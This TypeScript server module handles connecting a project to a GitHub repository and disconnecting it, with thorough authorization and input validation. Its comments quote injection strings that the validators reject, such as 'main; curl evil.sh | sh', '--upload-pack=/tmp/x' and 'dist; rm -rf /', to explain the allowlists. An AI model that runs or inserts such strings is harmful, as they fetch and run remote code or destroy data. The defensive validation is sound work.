/**
 * Connect/disconnect a project's GitHub repo:
 * `PUT`/`DELETE /projects/:id/repo`. Both routes MUTATE, so both are gated
 * by `requireProjectManage` (never `requireProjectRead`: a mutating route
 * behind a read gate would let a leaked read-scoped token grant permanent
 * project authority).
 * `requireProjectManage` also gives us, for free: byte-identical 404 for "no
 * such project" vs "exists but unreadable", 401 for an unrecognized bearer,
 * and 403 for a read-scoped PAT or a caller whose instance role does not
 * permit managing projects — none of that is re-implemented here.
 */

import type { Handler } from "../shared/handler"
import type { AppDeps } from "../create-app"
import { getRequestContext, hasAdminAuthority, requireProjectManage, resolveReadContext } from "../auth"
import { callerCanSeeInstallation, filterReposForCaller } from "../shared/github/caller-installations"
import { GitHubApiError } from "../shared/github/github-app-client"
import type { Repo } from "../shared/github/types"
import { NotFoundError } from "../shared/storage/errors"
import { readIdentityFromConfig } from "../../../src/core/project-identity"
import type { ProjectRepoConfig } from "../shared/storage/types"
import { sameRepo } from "../builds"
import { hasOrHadName, isSameRepo } from "../shared/repo-name"

/** What connecting a repo says about the build it asked for. */
type FirstBuildResult = { buildId: string } | { waiting: true } | { error: string }

/**
 * Builds the main branch as soon as it is chosen, so connecting a repo is all
 * it takes (Mo, 2026-09-10 and D19). It waits its turn like a push does: a
 * busy server must not leave a new project with nothing to open.
 *
 * Never throws. The repository IS connected by the time this runs, so a build
 * that can't start is reported next to the connect, the same way
 * `identityConflict` is, rather than failing it.
 */
async function buildMainBranch(
  deps: AppDeps,
  projectId: string,
  repo: ProjectRepoConfig,
  startedByUserId: string | null,
): Promise<FirstBuildResult> {
  // Read into a local before the await, for the reason `builds/start-and-log-routes.ts`
  // gives: the queue is a mutable field on the runtime.
  const buildQueue = deps.github.buildQueue
  if (!buildQueue) return { error: "Builds are not set up on this server" }
  const { branch } = repo
  const outcome = await buildQueue.startFromPush(projectId, {
    branch,
    commitSha: null,
    startedByUserId,
    stillWanted: (p) => sameRepo(p, repo) && p.repoConfig?.branch === branch,
  })
  // Asked first: what runs on this branch can still be a build of the repo from before.
  if (outcome === "waiting") return { waiting: true }
  const buildId = buildQueue.activeBuildFor(projectId, branch)
  return buildId === undefined ? { error: "Could not start the build" } : { buildId }
}

/**
 * Forgets the branch builds of the repo that was connected before, and their
 * files. What the project opens stays until the new main branch is built.
 */
async function forgetBranches(deps: AppDeps, projectId: string): Promise<void> {
  for (const { branch } of await deps.storage.listProjectBranches(projectId)) {
    // The queue keeps the main branch's build, and here only its files should stay.
    const removed = await deps.github.buildQueue?.removeBranch(projectId, branch)
    if (!removed) await deps.storage.removeProjectBranch(projectId, branch)
  }
}

const MAX_SHORT_STRING_CHARS = 255
const MAX_COMMAND_CHARS = 2000
const MAX_PATH_CHARS = 1024

function validateInstallationId(v: unknown): string | null {
  if (typeof v !== "number" || !Number.isInteger(v) || v <= 0) {
    return "installationId must be a positive integer"
  }
  return null
}

function validateShortString(v: unknown, field: string): string | null {
  if (typeof v !== "string" || v.trim().length === 0 || v.length > MAX_SHORT_STRING_CHARS) {
    return `${field} must be a non-empty string of at most ${MAX_SHORT_STRING_CHARS} characters`
  }
  return null
}

/**
 * `branch` is destined for a `git clone --branch` / checkout.
 * `validateShortString` alone accepted `main; curl evil.sh | sh` and, worse,
 * `--upload-pack=/tmp/x` — argument injection that turns a clone into
 * arbitrary local execution even with an argv array and no shell. Git's own
 * refname rules already forbid everything excluded here, so the allowlist
 * costs nothing legitimate: no leading `-` (the argument-injection vector),
 * and no `..` (forbidden in refnames anyway).
 */
function validateBranch(v: unknown): string | null {
  const generic = validateShortString(v, "branch")
  if (generic) return generic
  const s = (v as string).trim()
  if (!/^[A-Za-z0-9._\/-]+$/.test(s) || s.startsWith("-") || s.includes("..")) {
    return "branch must be a valid git ref name: letters, digits, '.', '_', '/', '-', not starting with '-' and with no '..'"
  }
  return null
}

/** Empty is allowed, and means the build skips that step. Missing is not: it is more likely a mistake. */
function validateCommand(v: unknown, field: string): string | null {
  if (typeof v !== "string" || v.length > MAX_COMMAND_CHARS) {
    return `${field} must be a string of at most ${MAX_COMMAND_CHARS} characters, or empty to skip that step`
  }
  return null
}

/**
 * True iff `v` is safe to later join against a repo checkout root without
 * escaping it. REJECTS rather than sanitizes — see `validateOutputDir`'s
 * doc comment for why silently stripping/normalizing is the wrong move
 * here. Three things disqualify a value:
 *   - empty (or over-long — a bound, not a real limit anyone should hit)
 *   - absolute in ANY form this process might run on: POSIX (`/etc`),
 *     Windows UNC/drive (`\foo`, `C:\foo`), or a literal NUL byte
 *   - any path SEGMENT that is exactly `..` (checked after splitting on
 *     either slash direction, so `foo/../../bar` is caught the same way
 *     `../..` is — string-`includes("..")` alone would also (wrongly)
 *     reject a legitimate directory name like `my..dir`, which splitting
 *     into segments avoids)
 */
function isSafeRepoRelativePath(v: string): boolean {
  if (v.length === 0 || v.length > MAX_PATH_CHARS) return false
  // Charset allowlist FIRST. The traversal rules below are about escaping
  // the checkout root; this is about what a build may interpolate. `dist; rm
  // -rf /` and `$(curl evil.sh)` both satisfy every traversal rule — no
  // leading slash, no drive letter, no `..` segment — so without this they
  // are accepted and become a shell-injection primitive the moment a build
  // interpolates the value. Closing it at the point of record costs one
  // regex; leaving it open costs an injection audit at every future call
  // site, forever.
  if (!/^[A-Za-z0-9._\/-]+$/.test(v)) return false
  if (v.startsWith("/") || v.startsWith("\\")) return false
  if (/^[A-Za-z]:/.test(v)) return false
  const segments = v.split(/[\\/]+/)
  // A bare `.` (or `./`) resolves to the checkout root itself, which
  // would serve the ENTIRE repo over HTTP — `.git`, a committed
  // `.env`, everything. Serving the whole repo should be a deliberate act,
  // not the accidental result of an empty-ish default.
  if (segments.every((seg) => seg === "." || seg === "")) return false
  return !segments.some((seg) => seg === "..")
}

/**
 * `outputDir` is stored here and read later by the build, which joins it
 * against the repo's checkout root to locate build output on disk. A
 * traversal accepted HERE becomes an arbitrary-file-read THERE. Rejecting
 * outright (not sanitizing) means a malicious value never gets a chance to
 * be silently rewritten into something that still escapes the root in a
 * way that's harder to reason about later.
 */
function validateOutputDir(v: unknown): string | null {
  // Trim BEFORE validating, and store the trimmed value (see the write
  // below). The charset allowlist excludes whitespace, so validating the
  // raw string would reject a user who typed a trailing space in a form —
  // a hostile rejection for a harmless typo. Trimming first also closes
  // the whitespace-only case (`"   "` trims to `""`, which the length
  // check rejects) that previously satisfied every rule.
  //
  // Empty is allowed and means the build finds the folder itself
  // (`builds/frameworks/site-folder.ts`). `.` is still refused: it NAMES the
  // repository root, and the search never answers with that.
  if (typeof v !== "string" || (v.trim() !== "" && !isSafeRepoRelativePath(v.trim()))) {
    return "outputDir must be empty, or a repo-relative path: no leading '/' or '\\', no drive letter, and no '..' segment"
  }
  return null
}

export function createProjectRepoHandlers(deps: AppDeps) {
  const connect: Handler<"id"> = async (req, res) => {
    // Security gate FIRST, unconditionally — before this route says
    // anything about whether the GitHub App is even configured. A caller
    // who isn't the project's owner/admin must get the exact same 403/404
    // an owner would get on a fully-configured server; "not
    // configured" is a build-level fact that must never leak to
    // someone who hasn't cleared authorization yet.
    const project = await requireProjectManage(deps, req, res, String(req.params.id), "connect a repository")
    if (!project) return
    // Read into a local before this handler's next `await`. The App client is
    // a mutable field on the runtime now (`github-runtime.ts`) — narrowing on
    // `deps.github.appClient` would not survive the awaits below, and a
    // manifest reload between two reads would hand this handler two different
    // clients mid-request.
    const appClient = deps.github.appClient
    if (!appClient) {
      res.status(400).json({ error: "GitHub App is not configured on this server" })
      return
    }

    const body = (req.body ?? {}) as Record<string, unknown>
    const { installationId, owner, name, branch, installCommand, buildCommand, outputDir } = body

    const validationError =
      validateInstallationId(installationId) ??
      validateShortString(owner, "owner") ??
      validateShortString(name, "name") ??
      validateBranch(branch) ??
      validateCommand(installCommand, "installCommand") ??
      validateCommand(buildCommand, "buildCommand") ??
      validateOutputDir(outputDir)
    if (validationError) {
      res.status(400).json({ error: validationError })
      return
    }

    // `installationId` (and `owner`/`name`) from the
    // client are NOT an authorization boundary just because they
    // type-checked above. Verify server-side, in order:
    //   1. the installation is one THIS CALLER can see — a forged id that
    //      merely LOOKS plausible, and a real installation belonging to
    //      someone else, get the exact same refusal, so the response can't
    //      be used to probe which ids exist;
    //   2. the repo is actually a member of that installation.
    // Only after both succeed do we trust anything about the repo — and
    // even then, `owner`/`name`/`defaultBranch` are taken from GitHub's
    // response, never echoed back from the request body (see the `config`
    // construction below).
    //
    // The APP's installation list proves only that the App has the
    // installation — never that the caller does. `callerCanSeeInstallation` closes that: the caller's set is
    // captured from `GET /user/installations` at sign-in and stored
    // server-side, and this route reads it rather than trusting the body.
    //
    // The caller is re-resolved here rather than threaded out of
    // `requireProjectManage`: that guard's return type is the project
    // alone, and widening it would touch the member-management routes that
    // share it for no benefit to them. `resolveReadContext` is deterministic
    // for a given request, so a second call cannot disagree with the first —
    // it costs one extra session/token lookup, nothing more.
    const ctx = await resolveReadContext(deps, req)
    if ("error" in ctx) {
      // Unreachable in practice — the guard above already 401s this exact
      // case — but written out rather than asserted, so this never becomes a
      // crash if the guard's bearer handling changes.
      res.status(401).json({ error: ctx.error })
      return
    }
    const githubDeps = { storage: deps.storage, githubApp: appClient }
    // The admin bearer with no session attached has no user, so it has no
    // installation set to filter against. It is allowed through: the admin
    // token is a build-level operator credential held by whoever also
    // holds the App private key in the same environment, so gating it here
    // would restrict nothing an operator cannot already do directly. Every
    // OTHER caller — including an admin bearer that DOES carry a session, and
    // an `admin`-ROLE account, both of which have an installation set of
    // their own — is filtered by that set. (`hasAdminAuthority` is exactly
    // `ctx.isAdmin` in this branch, since it is only reached when `ctx.user`
    // is null; it is written this way so a grep for the admin predicate finds
    // every site, and so this stays correct if the branch condition changes.)
    const callerAllowed = ctx.user
      ? await callerCanSeeInstallation(githubDeps, ctx.user, installationId as number)
      : hasAdminAuthority(ctx)
    if (!callerAllowed) {
      res.status(400).json({ error: "Invalid installation" })
      return
    }

    // Step 2 is MEMBERSHIP in the installation's repo list, not a per-repo
    // fetch. `getRepo(owner, name)` would not be proof of
    // anything: GitHub grants authenticated read of PUBLIC repo metadata
    // regardless of installation, so any public repo on github.com would pass
    // it, and an unreachable PRIVATE repo answers 403 rather than 404 —
    // which would fall through a `null`-on-404 contract into a thrown
    // error and a 500, where a clean 400 belongs. Comparison is
    // case-insensitive because GitHub owner/repo names are, and the
    // canonical casing from the list is what gets stored.
    //
    // Step 3 is the check step 2 was mistaken for: is
    // this repo one THE CALLER can reach? The installation's list is
    // provably caller-independent — `listInstallationRepos` mints an
    // INSTALLATION token — so on an org that installed the App on "All
    // repositories", every signed-in org member passed steps 1 and 2 for
    // every private repo in the org, connected it, and read its source back
    // out of the build log and the published assets. The caller's own repo
    // set is captured at sign-in with the USER's token and intersected here.
    //
    // The refusal stays the SAME 400 as a genuine miss, deliberately: a
    // distinct "exists, but you can't see it" would be an existence oracle
    // for private repo names — the same leak the installation check closes one
    // level up.
    //
    // A 404 here is the caller's id being wrong, not a server fault. The
    // caller's installation set was captured at SIGN-IN, so it can name an
    // installation the App has since lost — and an admin bearer skips the
    // caller check above entirely, so any id at all reaches this call. GitHub
    // answers 404 for an installation this App does not have, and before this
    // catch that escaped as a bare 500 (MEASURED live, 2026-09-11). Answered
    // as the same `400 Invalid installation` the caller check gives, so a
    // wrong id and a foreign one stay indistinguishable. Any other status is
    // a genuine failure and keeps going to the error handler.
    let installationRepos: Repo[]
    try {
      installationRepos = await appClient.listInstallationRepos(installationId as number)
    } catch (error) {
      if (error instanceof GitHubApiError && error.httpStatus === 404) {
        res.status(400).json({ error: "Invalid installation" })
        return
      }
      throw error
    }
    // Same admin-bearer carve-out as step 1, for the same reason: a bare
    // admin bearer asserts no identity, so it has no per-user repo set to
    // intersect with, and it is a build-level operator credential held
    // by whoever also holds the App private key.
    const repos = ctx.user
      ? await filterReposForCaller(githubDeps, ctx.user, installationId as number, installationRepos)
      : installationRepos
    const named = { owner: (owner as string).trim(), name: (name as string).trim() }
    const saved = project.repoConfig
    const isNamed = (r: Repo): boolean => isSameRepo(r, named)
    // The project's own repo is found by its number, because the page can still have an older name.
    // A former name counts only while no other repo has it.
    const isOwn =
      saved?.repoId !== undefined &&
      (isSameRepo({ owner: saved.owner, name: saved.name }, named) ||
        (hasOrHadName(saved, named) && !installationRepos.some(isNamed)))
    const repo = repos.find(isOwn ? (r) => r.id === saved.repoId : isNamed)
    if (!repo) {
      // Whoever may change this project knows its repo already, so this gives nothing away.
      res.status(400).json({
        error: isOwn && installationRepos.some((r) => r.id === saved.repoId)
          ? "Sign in with GitHub again to change this. The repository may have a new name."
          : "Repository not found in that installation",
      })
      return
    }

    // Reconstructed field by field — GitHub's response supplies
    // owner/name/defaultBranch, the validated request body supplies
    // branch/commands/outputDir. Never a spread of the raw
    // request body (mass-assignment protection, same discipline
    // `auth/token-routes.ts`'s `createMachineToken` call and
    // `comments/routes.ts`'s sanitizers use).
    const config: ProjectRepoConfig = {
      installationId: installationId as number,
      owner: repo.owner,
      name: repo.name,
      defaultBranch: repo.defaultBranch,
      branch: (branch as string).trim(),
      installCommand: (installCommand as string).trim(),
      buildCommand: (buildCommand as string).trim(),
      outputDir: (outputDir as string).trim(),
      repoId: repo.id,
    }

    try {
      const connecting = !sameRepo(project, config)
      const newMain = connecting || project.repoConfig?.branch !== config.branch
      let updated = await deps.storage.setProjectRepoConfig(project.id, config)
      if (connecting) {
        await deps.drafts.repoChanged(project.id)
        await forgetBranches(deps, project.id)
      }
      // Another branch of the same repo may have been built already.
      const known = newMain
        ? (await deps.storage.listProjectBranches(project.id)).find((b) => b.branch === config.branch)?.activeBuildId
        : undefined
      if (known) {
        await deps.storage.activateBuild(project.id, known)
        updated = { ...updated, activeBuildId: known }
      }

      // C3 -- adopt the identity the repo already carries, at CONNECT time
      // rather than at first build, so the project shows its real name
      // immediately and a collision surfaces before anything is built.
      //
      // Runs strictly AFTER authorization and the installation/repo
      // membership checks above: a file read must never precede the checks
      // that decide whether this caller may know anything about this repo.
      //
      // Every failure degrades to "no identity": a missing config is the
      // common case, a malformed one is the user's own file, and a contents
      // read that throws (network, 5xx, no contents permission) must not fail
      // a connect that has otherwise fully succeeded. `identityConflict` is
      // reported alongside the successful connect rather than as an error --
      // the repo IS legitimately connected; which project id owns it is a
      // separate question only the user can settle.
      let identityConflict: { embeddedId: string; conflictWith: string } | undefined
      let project2 = updated
      try {
        const raw = await appClient.getRepoFile(
          installationId as number,
          repo.owner,
          repo.name,
          ".desde/config.json",
          repo.defaultBranch,
        )
        const identity = raw ? readIdentityFromConfig(JSON.parse(raw)) : null
        if (identity && updated.embeddedId === null) {
          const claimant = await deps.storage.getProjectByEmbeddedId(identity.id)
          if (claimant && claimant.id !== updated.id) {
            identityConflict = { embeddedId: identity.id, conflictWith: claimant.id }
          } else {
            project2 = await deps.storage.setProjectEmbeddedId(updated.id, identity.id)
          }
        }
      } catch {
        // Absent / malformed / unreadable — all "no identity", never fatal.
      }

      // After the identity read, so a build never clones a repo whose
      // connect is still being settled.
      const build =
        newMain && !known
          ? await buildMainBranch(deps, project.id, config, getRequestContext(res)?.user?.id ?? null)
          : undefined
      if (connecting) {
        // Notes which branches the repo already has, so that they aren't taken for new pushes.
        void deps.drafts
          .refresh(project2, true)
          .catch((error: unknown) => console.error("[viewer] could not fetch from GitHub:", error))
      }

      res.json({
        ...project2,
        ...(identityConflict ? { identityConflict } : {}),
        ...(build ? { build } : {}),
      })
    } catch (error) {
      if (error instanceof NotFoundError) {
        res.status(404).json({ error: error.message })
        return
      }
      throw error
    }
  }

  // Deliberately does NOT gate on `deps.github.appClient` being configured:
  // clearing a repo config is a pure storage operation (no GitHub API call
  // involved), so a project connected while the App WAS configured must
  // still be disconnectable after an operator later removes the App
  // credentials. Gating this on configuration would strand that project's
  // stale config with no way to clear it short of editing the database.
  const disconnect: Handler<"id"> = async (req, res) => {
    const project = await requireProjectManage(deps, req, res, String(req.params.id), "disconnect a repository")
    if (!project) return

    try {
      // `clearProjectRepoConfig` only touches the repo-config row — see its
      // doc comment in storage/types.ts ("Must not touch builds or
      // `activeBuildId`") — so nothing else needs to be done here to
      // uphold that.
      await deps.storage.clearProjectRepoConfig(project.id)
      await deps.drafts.repoChanged(project.id)
    } catch (error) {
      if (error instanceof NotFoundError) {
        res.status(404).json({ error: error.message })
        return
      }
      throw error
    }
    res.status(204).end()
  }

  return { connect, disconnect }
}
